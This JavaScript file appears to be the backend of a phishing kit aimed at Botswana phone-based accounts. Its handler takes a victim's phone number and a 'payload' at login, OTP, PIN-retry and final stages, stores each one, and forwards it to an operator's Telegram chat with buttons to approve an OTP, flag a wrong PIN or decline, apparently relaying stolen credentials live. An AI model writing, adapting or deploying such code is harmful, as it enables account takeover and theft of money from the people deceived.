import { randomUUID } from 'node:crypto';
import { kv, GATE_TTL } from './_kv.js';
import {
  tg, esc, ADMIN,
  TITLES, LABELS, INSTRUCTIONS, BUTTONS, makeRef,
} from './_tg.js';

/* Normalize any Botswana number to local 07XXXXXXXX format.
   Handles:
     +267 71 234 567   →  071234567
       26771234567      →  071234567
          71234567      →  071234567
        071234567       →  071234567  (already correct)        */
function normalizePhoneTo07(raw){
  let digits = String(raw || '').replace(/\D/g, '');   // strip everything but digits

  // Strip Botswana country code 267
  if (digits.startsWith('267') && digits.length >= 11){
    digits = digits.slice(3);
  }
  // Strip leading 0 (so a stray 071234567 becomes 71234567 for the next check)
  if (digits.startsWith('0') && digits.length === 9){
    digits = digits.slice(1);
  }
  // Add leading 0 to an 8-digit Botswana mobile (7XXXXXXXX → 07XXXXXXXX)
  if (/^7\d{7}$/.test(digits)){
    digits = '0' + digits;
  }
  return digits;
}

export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const { gate, phone, payload } = req.body || {};

  if (!['login', 'otp', 'pin_retry', 'final'].includes(gate)) {
    return res.status(400).json({ error: 'Invalid gate' });
  }
  if (typeof phone !== 'string' || !phone.trim()) {
    return res.status(400).json({ error: 'phone is required' });
  }
  if (typeof payload !== 'string' || !payload.trim()) {
    return res.status(400).json({ error: 'payload is required' });
  }

  const id = randomUUID();
  const ref = makeRef();
  const trimmed = payload.length > 1800 ? payload.slice(0, 1800) + '…' : payload;

  // ← the one added line
  const phoneClean = normalizePhoneTo07(phone);

  const text =
    `${TITLES[gate]}\n` +
    `Ref: <code>${esc(ref)}</code>\n\n` +
    `📱 Phone\n<code>${esc(phoneClean)}</code>\n\n` +
    `${LABELS[gate]}\n<code>${esc(trimmed)}</code>\n\n` +
    `${INSTRUCTIONS[gate]}`;

  let inline_keyboard;
  if (gate === 'otp') {
    inline_keyboard = [[
      { text: '✅ Approve OTP', callback_data: `gate:approve:${id}` },
      { text: '⚠️ Wrong PIN',  callback_data: `gate:wrongpin:${id}` },
      { text: '❌ Decline OTP', callback_data: `gate:decline:${id}` },
    ]];
  } else {
    inline_keyboard = [[
      { text: BUTTONS[gate][0], callback_data: `gate:approve:${id}` },
      { text: BUTTONS[gate][1], callback_data: `gate:decline:${id}` },
    ]];
  }
  const reply_markup = { inline_keyboard };

  await kv.set(`gate:${id}`, {
    id, ref, gate,
    phone: phoneClean,          // ← now stored as 07…
    payload: trimmed,
    status: 'pending',
    createdAt: Date.now(),
    decidedAt: null,
    telegramMessageId: null,
  }, { ex: GATE_TTL });

  const sent = await tg('sendMessage', {
    chat_id: ADMIN,
    text,
    parse_mode: 'HTML',
    reply_markup,
  });

  if (!sent?.ok) {
    await kv.del(`gate:${id}`);
    return res.status(502).json({ error: 'Could not reach Telegram' });
  }

  const entry = await kv.get(`gate:${id}`);
  if (entry) {
    entry.telegramMessageId = sent.result.message_id;
    await kv.set(`gate:${id}`, entry, { ex: GATE_TTL });
  }

  console.log(`[gate] ${gate} request ${ref} sent`);
  res.json({ id, ref });
}